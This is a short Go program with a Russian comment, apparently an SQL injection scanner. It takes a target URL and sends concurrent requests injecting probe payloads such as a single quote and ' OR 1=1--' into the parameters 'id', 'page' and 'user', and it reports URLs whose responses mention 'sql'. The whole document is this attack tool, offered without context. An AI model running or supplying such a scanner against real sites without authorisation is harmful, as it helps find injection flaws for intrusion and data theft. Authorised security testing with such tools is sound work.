package main

import (
    "fmt"
    "io/ioutil"
    "net/http"
    "os"
    "strings"
    "sync"
)

func main() {
    target := os.Args[1]
    var wg sync.WaitGroup
    
    // SQL инъекции
    payloads := []string{"'", "\"", " OR 1=1--"}
    params := []string{"id", "page", "user"}
    
    for _, param := range params {
        for _, payload := range payloads {
            wg.Add(1)
            go func(p, pl string) {
                defer wg.Done()
                url := fmt.Sprintf("%s?%s=%s", target, p, pl)
                resp, err := http.Get(url)
                if err != nil {
                    return
                }
                defer resp.Body.Close()
                body, _ := ioutil.ReadAll(resp.Body)
                if strings.Contains(string(body), "sql") {
                    fmt.Printf("[!] SQLi: %s\n", url)
                }
            }(param, payload)
        }
    }
    
    wg.Wait()
}